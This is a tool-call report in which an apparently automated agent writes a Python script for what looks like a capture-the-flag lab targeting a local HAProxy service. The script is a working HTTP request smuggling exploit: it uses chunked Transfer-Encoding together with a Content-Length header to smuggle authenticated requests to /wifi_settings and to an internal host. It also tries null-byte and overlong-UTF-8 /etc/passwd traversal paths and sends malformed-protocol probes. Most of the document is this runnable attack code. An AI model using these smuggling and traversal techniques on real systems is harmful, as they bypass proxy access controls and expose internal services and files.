# Tool Call Report: write_file

## Basic Info

- **Tool**: write_file
- **Task**: 1-20
- **Identifier**: fix_h20_decode_bug
- **Call ID**: 3JG6NwiojH6BR2Ibvt944oiMtLN

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
content: |-
    import socket, re, time

    TARGET = ("127.0.0.1", 32852)

    def recv_t(sock, dur):
        sock.settimeout(0.2)
        data = b""
        end = time.time() + dur
        while time.time() < end:
            try:
                c = sock.recv(8192)
                if not c: break
                data += c
            except socket.timeout:
                continue
            except: break
        return data

    def login_ka():
        s = socket.create_connection(TARGET, timeout=3)
        s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        body = b"username=test&password=test"
        req = b"POST /login HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 27\r\nConnection: keep-alive\r\n\r\n" + body
        s.sendall(req)
        r = recv_t(s, 1.5)
        m = re.search(rb"Set-Cookie:\s*(session=[^;\r\n]+)", r)
        return s, (m.group(1).decode() if m else None)

    def make_smuggle(smuggled_bytes):
        outer_body = b"0\r\n\r\n" + smuggled_bytes
        outer = (b"POST / HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nContent-Type: application/x-www-form-urlencoded\r\n"
                 b"Transfer-Encoding: chunked\r\nContent-Length: " + str(len(outer_body)).encode() +
                 b"\r\nConnection: keep-alive\r\n\r\n" + outer_body)
        return outer

    KNOWN_CLS = {"3090","3170","207","4115","5040","5293","734","7764","153","199","452","265","300","0","167","271","342","3168","3456","337","231"}

    def analyze(raw_data, label):
        d = raw_data.decode("latin-1", errors="replace")
        sts = re.findall(r"HTTP/1\.[01] (\d{3})", d)
        cls = re.findall(r"Content-Length:\s*(\d+)", d)
        flags = re.findall(r"flag\{[^}]+\}", d, re.I)
        unknown = [c for c in cls if c not in KNOWN_CLS]
        print(f"  {label}: sts={sts} CLs={cls}", end="")
        if flags:
            print(f" [!!!] FLAG: {flags}")
        elif unknown:
            print(f" [NEW] CL: {unknown}")
        else:
            print(" (known)")
        return d, sts, cls, flags, unknown

    def show_bodies(d, min_resp=1):
        parts = re.split(r"(?=HTTP/1\.[01] \d{3})", d)
        for i, p in enumerate(parts):
            if not p.startswith("HTTP") or i < min_resp: continue
            hdr_end = p.find("\r\n\r\n")
            if hdr_end >= 0:
                body = p[hdr_end+4:]
                hdrs = p[:hdr_end]
                print(f"  [resp{i}] {hdrs.split(chr(13)+chr(10))[0]}")
                if body:
                    print(f"    body({len(body)}B): {repr(body[:500])}")

    print("=" * 60)
    print("H20: HAProxy Error Reflection & Protocol Boundary Probe")
    print("=" * 60)

    # P1: Long URI (8KB)
    print("\n[P1] Extremely long URI (8KB)")
    s = socket.create_connection(TARGET, timeout=5)
    long_path = "/" + "A" * 8000
    req = f"GET {long_path} HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nConnection: close\r\n\r\n".encode()
    s.sendall(req)
    data = recv_t(s, 3)
    s.close()
    d, _, _, flags, unk = analyze(data, "LONG-URI-8K")
    show_bodies(d)
    if flags: print("  [!!!] FLAG FOUND!")

    # P1b: Very long header (16KB)
    print("\n[P1b] Extremely long header value (16KB)")
    s = socket.create_connection(TARGET, timeout=5)
    req = (b"GET /login HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nX-Long: " + b"B" * 16000 + b"\r\nConnection: close\r\n\r\n")
    s.sendall(req)
    data = recv_t(s, 3)
    s.close()
    d, _, _, flags, unk = analyze(data, "LONG-HEADER-16K")
    show_bodies(d)
    if flags: print("  [!!!] FLAG FOUND!")

    # P1c: Incomplete request (timeout)
    print("\n[P1c] Incomplete request (partial, wait timeout)")
    s = socket.create_connection(TARGET, timeout=10)
    s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    s.sendall(b"GET /UNIQUE_TIMEOUT_MARKER_99 HTTP/1.1\r\nHost: 127.0.0.1:32852\r\n")
    data = recv_t(s, 12)
    s.close()
    if data:
        d, _, _, flags, unk = analyze(data, "TIMEOUT-INCOMPLETE")
        print(f"  total={len(data)}B")
        show_bodies(d)
        if flags: print("  [!!!] FLAG FOUND!")
    else:
        print("  TIMEOUT-INCOMPLETE: 0B (silently dropped)")

    # P1d: Null byte in URI
    print("\n[P1d] Null byte in URI")
    s = socket.create_connection(TARGET, timeout=5)
    req = b"GET /flag%00admin HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nConnection: close\r\n\r\n"
    s.sendall(req)
    data = recv_t(s, 2)
    s.close()
    d, _, _, flags, unk = analyze(data, "NULL-URI")
    show_bodies(d)
    if flags: print("  [!!!] FLAG FOUND!")

    # P2: OPTIONS * body confirm
    print("\n[P2] OPTIONS * direct")
    s = socket.create_connection(TARGET, timeout=3)
    req = b"OPTIONS * HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nConnection: close\r\n\r\n"
    s.sendall(req)
    data = recv_t(s, 2)
    s.close()
    print(f"  OPTIONS * raw({len(data)}B): {repr(data)}")

    # P3: TLS ClientHello
    print("\n[P3] TLS ClientHello to HTTP port")
    tls_hello = bytes([0x16, 0x03, 0x01, 0x00, 0x00, 0x39, 0x01, 0x00, 0x00, 0x35, 0x03, 0x03]) + b'\x00'*32 + bytes([0x00, 0x00, 0x02, 0x00, 0x2f, 0x01, 0x00, 0x00, 0x00])
    s = socket.create_connection(TARGET, timeout=5)
    s.sendall(tls_hello)
    data = recv_t(s, 3)
    s.close()
    print(f"  TLS response({len(data)}B): {repr(data[:200])}")
    if data and data[0] == 0x15:
        print("  [!] TLS Alert from HAProxy")

    # P4: Smuggled GET empty Host
    print("\n[P4] Smuggled GET empty Host")
    sock, cookie = login_ka()
    if cookie:
        smug = b"GET /wifi_settings HTTP/1.1\r\nHost:\r\nCookie: " + cookie.encode() + b"\r\nConnection: keep-alive\r\n\r\n"
        sock.sendall(make_smuggle(smug))
        time.sleep(0.3)
        data = recv_t(sock, 4)
        sock.close()
        d, _, _, flags, unk = analyze(data, "SMUG-EMPTY-HOST")
        show_bodies(d, min_resp=2)
        if flags: print("  [!!!] FLAG FOUND!")

    # P5: Smuggled GET Host:172.18.0.5:8001
    print("\n[P5] Smuggled GET Host:172.18.0.5:8001")
    sock, cookie = login_ka()
    if cookie:
        smug = b"GET / HTTP/1.1\r\nHost: 172.18.0.5:8001\r\nCookie: " + cookie.encode() + b"\r\nConnection: keep-alive\r\n\r\n"
        sock.sendall(make_smuggle(smug))
        time.sleep(0.3)
        data = recv_t(sock, 4)
        sock.close()
        d, _, _, flags, unk = analyze(data, "SMUG-INTERNAL-HOST")
        show_bodies(d, min_resp=2)
        if flags: print("  [!!!] FLAG FOUND!")

    # P6: Direct TCP to 172.18.0.5:8001
    print("\n[P6] Direct TCP 172.18.0.5:8001")
    try:
        s = socket.create_connection(("172.18.0.5", 8001), timeout=3)
        s.sendall(b"GET /devices/wifi_chipset/status HTTP/1.1\r\nHost: internal.router\r\nConnection: close\r\n\r\n")
        data = recv_t(s, 3)
        s.close()
        print(f"  Direct({len(data)}B): {repr(data[:400])}")
        flags = re.findall(rb"flag\{[^}]+\}", data, re.I)
        if flags: print(f"  [!!!] FLAG: {flags}")
    except Exception as e:
        print(f"  Unreachable: {e}")

    # P7: Smuggled long path 7KB
    print("\n[P7] Smuggled GET 7KB path")
    sock, cookie = login_ka()
    if cookie:
        long_path = "/" + "C" * 7000
        smug = f"GET {long_path} HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nCookie: {cookie}\r\nConnection: keep-alive\r\n\r\n".encode()
        sock.sendall(make_smuggle(smug))
        time.sleep(0.3)
        data = recv_t(sock, 4)
        sock.close()
        d, _, _, flags, unk = analyze(data, "SMUG-LONG-PATH-7K")
        show_bodies(d, min_resp=2)
        if flags: print("  [!!!] FLAG FOUND!")

    # P8: HTTP/0.9
    print("\n[P8] HTTP/0.9 (path only)")
    s = socket.create_connection(TARGET, timeout=3)
    s.sendall(b"/login\r\n")
    data = recv_t(s, 2)
    s.close()
    print(f"  HTTP/0.9({len(data)}B): {repr(data[:200])}")

    # P9: Unicode variants
    print("\n[P9] Unicode path variants")
    variants = [
        ("/login%E2%80%8B", "zero-width encoded"),
        ("/%c0%af/etc/passwd", "overlong UTF-8"),
    ]
    for path, desc in variants:
        s = socket.create_connection(TARGET, timeout=3)
        req = f"GET {path} HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nConnection: close\r\n\r\n".encode()
        s.sendall(req)
        data = recv_t(s, 2)
        s.close()
        d, _, _, flags, unk = analyze(data, f"UNI-{desc}")
        if flags: print(f"  [!!!] FLAG: {flags}")
        time.sleep(0.2)

    # P10: GET /wifi_settings compare with HEAD 500
    print("\n[P10] GET /wifi_settings auth (compare HEAD 500)")
    sock, cookie = login_ka()
    if cookie:
        smug = (f"GET /wifi_settings HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nCookie: {cookie}\r\n"
                f"Connection: keep-alive\r\n\r\n").encode()
        sock.sendall(make_smuggle(smug))
        time.sleep(0.3)
        data = recv_t(sock, 4)
        sock.close()
        d, _, _, flags, unk = analyze(data, "GET-wifi-smug")
        if flags: print(f"  [!!!] FLAG: {flags}")

    print("\n[DONE]")
file: /tmp/h20_haproxy_error.py
force: true
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] [write_file] start writing file: /tmp/h20_haproxy_error.py
[info] [write_file] write success. file: /tmp/h20_haproxy_error.py
[info] [write_file] content length: 8124 bytes
[info] [write_file] parent directory: /tmp/
[info] [write_file] file stat size: 8124, mod_time: 2026-12-04 12:50:21.98941364 +0800 CST
``````````

## STDERR

(empty)
